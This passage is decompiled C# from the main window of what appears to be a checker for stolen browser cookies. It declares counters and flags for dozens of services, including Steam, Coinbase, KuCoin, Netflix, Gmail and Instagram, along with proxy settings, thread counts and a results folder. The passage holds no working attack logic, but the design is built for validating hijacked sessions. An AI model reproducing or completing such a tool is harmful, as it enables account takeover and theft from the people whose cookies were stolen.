						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_buff.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x04000001 RID: 1
		private List<string> sourceList = new List<string>();

		// Token: 0x04000002 RID: 2
		private List<string> srvforcheck = new List<string>();

		// Token: 0x04000003 RID: 3
		private List<string> proxyList = new List<string>();

		// Token: 0x04000004 RID: 4
		private int filesCounter = 0;

		// Token: 0x04000005 RID: 5
		private int remainsCounter = 0;

		// Token: 0x04000006 RID: 6
		private int cookiesCounter = 0;

		// Token: 0x04000007 RID: 7
		private int valideCounter = 0;

		// Token: 0x04000008 RID: 8
		private int errorCounter = 0;

		// Token: 0x04000009 RID: 9
		private int steamCounter = 0;

		// Token: 0x0400000A RID: 10
		private int robloxCounter = 0;

		// Token: 0x0400000B RID: 11
		private int humbleCounter = 0;

		// Token: 0x0400000C RID: 12
		private int freebtcCounter = 0;

		// Token: 0x0400000D RID: 13
		private int amazonCounter = 0;

		// Token: 0x0400000E RID: 14
		private int coinbaseCounter = 0;

		// Token: 0x0400000F RID: 15
		private int hitbtcCounter = 0;

		// Token: 0x04000010 RID: 16
		private int kucoinCounter = 0;

		// Token: 0x04000011 RID: 17
		private int kryptexCounter = 0;

		// Token: 0x04000012 RID: 18
		private int poloniexCounter = 0;

		// Token: 0x04000013 RID: 19
		private int netflixCounter = 0;

		// Token: 0x04000014 RID: 20
		private int wordpressCounter = 0;

		// Token: 0x04000015 RID: 21
		private int poeCounter = 0;

		// Token: 0x04000016 RID: 22
		private int psnCounter = 0;

		// Token: 0x04000017 RID: 23
		private int youtubeCounter = 0;

		// Token: 0x04000018 RID: 24
		private int twitchCounter = 0;

		// Token: 0x04000019 RID: 25
		private int tiktokCounter = 0;

		// Token: 0x0400001A RID: 26
		private int instagramCounter = 0;

		// Token: 0x0400001B RID: 27
		private int twitterCounter = 0;

		// Token: 0x0400001C RID: 28
		private int facebookCounter = 0;

		// Token: 0x0400001D RID: 29
		private int genshinCounter = 0;

		// Token: 0x0400001E RID: 30
		private int tarkovCounter = 0;

		// Token: 0x0400001F RID: 31
		private int ramblerCounter = 0;

		// Token: 0x04000020 RID: 32
		private int gpayCounter = 0;

		// Token: 0x04000021 RID: 33
		private int yahooCounter = 0;

		// Token: 0x04000022 RID: 34
		private int gmailCounter = 0;

		// Token: 0x04000023 RID: 35
		private int funpayCounter = 0;

		// Token: 0x04000024 RID: 36
		private int igCounter = 0;

		// Token: 0x04000025 RID: 37
		private int buffCounter = 0;

		// Token: 0x04000026 RID: 38
		public static string ytsubs = string.Empty;

		// Token: 0x04000027 RID: 39
		public static string twsubs = string.Empty;

		// Token: 0x04000028 RID: 40
		public static string instsubs = string.Empty;

		// Token: 0x04000029 RID: 41
		public static string twittersubs = string.Empty;

		// Token: 0x0400002A RID: 42
		public static string ttsubs = string.Empty;

		// Token: 0x0400002B RID: 43
		public static string searchQ = string.Empty;

		// Token: 0x0400002C RID: 44
		public static string searchQ2 = string.Empty;

		// Token: 0x0400002D RID: 45
		public static string searchQ3 = string.Empty;

		// Token: 0x0400002E RID: 46
		private int proxytyp = 0;

		// Token: 0x0400002F RID: 47
		private int errcount = 1;

		// Token: 0x04000030 RID: 48
		private int thrcnt = 20;

		// Token: 0x04000031 RID: 49
		private int timeoutcnt = 7000;

		// Token: 0x04000032 RID: 50
		public Process process = Process.GetCurrentProcess();

		// Token: 0x04000033 RID: 51
		private bool stop = true;

		// Token: 0x04000034 RID: 52
		private bool upproxy = false;

		// Token: 0x04000035 RID: 53
		private bool rus = true;

		// Token: 0x04000036 RID: 54
		public static bool steam_sfl = false;

		// Token: 0x04000037 RID: 55
		public static bool roblox_sfl = false;

		// Token: 0x04000038 RID: 56
		public static bool humble_sfl = false;

		// Token: 0x04000039 RID: 57
		public static bool psn_sfl = false;

		// Token: 0x0400003A RID: 58
		public static bool poe_sfl = false;

		// Token: 0x0400003B RID: 59
		public static bool genshin_sfl = false;

		// Token: 0x0400003C RID: 60
		public static bool tarkov_sfl = false;

		// Token: 0x0400003D RID: 61
		public static bool freebtc_sfl = false;

		// Token: 0x0400003E RID: 62
		public static bool coinbase_sfl = false;

		// Token: 0x0400003F RID: 63
		public static bool hitbtc_sfl = false;

		// Token: 0x04000040 RID: 64
		public static bool kucoin_sfl = false;

		// Token: 0x04000041 RID: 65
		public static bool kryptex_sfl = false;

		// Token: 0x04000042 RID: 66
		public static bool poloniex_sfl = false;

		// Token: 0x04000043 RID: 67
		public static bool youtube_sfl = false;

		// Token: 0x04000044 RID: 68
		public static bool twitch_sfl = false;

		// Token: 0x04000045 RID: 69
		public static bool tiktok_sfl = false;

		// Token: 0x04000046 RID: 70
		public static bool insta_sfl = false;

		// Token: 0x04000047 RID: 71
		public static bool twitter_sfl = false;

		// Token: 0x04000048 RID: 72
		public static bool fb_sfl = false;

		// Token: 0x04000049 RID: 73
		public static bool amazon_sfl = false;

		// Token: 0x0400004A RID: 74
		public static bool netflix_sfl = false;

		// Token: 0x0400004B RID: 75
		public static bool wordpress_sfl = false;

		// Token: 0x0400004C RID: 76
		public static bool gpay_sfl = false;

		// Token: 0x0400004D RID: 77
		public static bool ig_sfl = false;

		// Token: 0x0400004E RID: 78
		public static bool rambler_sfl = false;

		// Token: 0x0400004F RID: 79
		public static bool yahoo_sfl = false;

		// Token: 0x04000050 RID: 80
		public static bool gmail_sfl = false;

		// Token: 0x04000051 RID: 81
		public static bool funpay_sfl = false;

		// Token: 0x04000052 RID: 82
		public static bool buff_sfl = false;

		// Token: 0x04000053 RID: 83
		public static bool steam_t = false;

		// Token: 0x04000054 RID: 84
		public static bool roblox_t = false;

		// Token: 0x04000055 RID: 85
		public static bool humble_t = false;

		// Token: 0x04000056 RID: 86
		public static bool psn_t = false;

		// Token: 0x04000057 RID: 87
		public static bool poe_t = false;

		// Token: 0x04000058 RID: 88
		public static bool genshin_t = false;

		// Token: 0x04000059 RID: 89
		public static bool tarkov_t = false;

		// Token: 0x0400005A RID: 90
		public static bool freebtc_t = false;

		// Token: 0x0400005B RID: 91
		public static bool coinbase_t = false;

		// Token: 0x0400005C RID: 92
		public static bool hitbtc_t = false;

		// Token: 0x0400005D RID: 93
		public static bool kucoin_t = false;

		// Token: 0x0400005E RID: 94
		public static bool kryptex_t = false;

		// Token: 0x0400005F RID: 95
		public static bool poloniex_t = false;

		// Token: 0x04000060 RID: 96
		public static bool youtube_t = false;

		// Token: 0x04000061 RID: 97
		public static bool twitch_t = false;

		// Token: 0x04000062 RID: 98
		public static bool tiktok_t = false;

		// Token: 0x04000063 RID: 99
		public static bool insta_t = false;

		// Token: 0x04000064 RID: 100
		public static bool twitter_t = false;

		// Token: 0x04000065 RID: 101
		public static bool fb_t = false;

		// Token: 0x04000066 RID: 102
		public static bool amazon_t = false;

		// Token: 0x04000067 RID: 103
		public static bool netflix_t = false;

		// Token: 0x04000068 RID: 104
		public static bool wordpress_t = false;

		// Token: 0x04000069 RID: 105
		public static bool gpay_t = false;

		// Token: 0x0400006A RID: 106
		public static bool ig_t = false;

		// Token: 0x0400006B RID: 107
		public static bool rambler_t = false;

		// Token: 0x0400006C RID: 108
		public static bool yahoo_t = false;

		// Token: 0x0400006D RID: 109
		public static bool gmail_t = false;

		// Token: 0x0400006E RID: 110
		public static bool funpay_t = false;

		// Token: 0x0400006F RID: 111
		public static bool buff_t = false;

		// Token: 0x04000070 RID: 112
		public static bool youtube_p = false;

		// Token: 0x04000071 RID: 113
		public static bool youtube_i = false;

		// Token: 0x04000072 RID: 114
		public static bool amazon_i = false;

		// Token: 0x04000073 RID: 115
		private bool ck = false;

		// Token: 0x04000074 RID: 116
		private List<Thread> ThreadList = new List<Thread>();

		// Token: 0x04000075 RID: 117
		private string time = DateTime.Now.ToString("HH.mm.ss");

		// Token: 0x04000076 RID: 118
		private string timestp = "01.12.2023 00:00:00";

		// Token: 0x04000077 RID: 119
		private string datetime = string.Empty;

		// Token: 0x04000078 RID: 120
		private string resfold = string.Empty;

		// Token: 0x04000079 RID: 121
		private string fileinfo = string.Empty;

		// Token: 0x0400007A RID: 122
		private string selpath = string.Empty;

		// Token: 0x0400007B RID: 123
		private string ytapikey = string.Empty;

		// Token: 0x0400007C RID: 124
		private string verssoft = string.Empty;

		// Token: 0x0400007D RID: 125
		private string yourversion = string.Empty;

		// Token: 0x0400007E RID: 126
		private string PathToFolder = Alphaleonis.Win32.Filesystem.Directory.GetCurrentDirectory() + "\\results_checker";

		// Token: 0x0400007F RID: 127
		private string PathCurrent = Alphaleonis.Win32.Filesystem.Directory.GetCurrentDirectory();

		// Token: 0x04000080 RID: 128
		private bool soft = false;

		// Token: 0x04000081 RID: 129
		private MD5 md5 = new MD5CryptoServiceProvider();

		// Token: 0x04000082 RID: 130
		private string infa = GetUHI.GetUHII;

		// Token: 0x04000083 RID: 131
		public static MainWindow.GetType GT = MainWindow.GetType.NONE;

		// Token: 0x04000084 RID: 132
		public static Random Random = new Random();

		// Token: 0x04000085 RID: 133
		public static Random Random2 = new Random();

		// Token: 0x02000003 RID: 3
		public new enum GetType
		{
			// Token: 0x040000BD RID: 189
			HTTP,
			// Token: 0x040000BE RID: 190
			SOCKS4,
			// Token: 0x040000BF RID: 191
			SOCKS5,
			// Token: 0x040000C0 RID: 192
			NONE
		}
	}
}
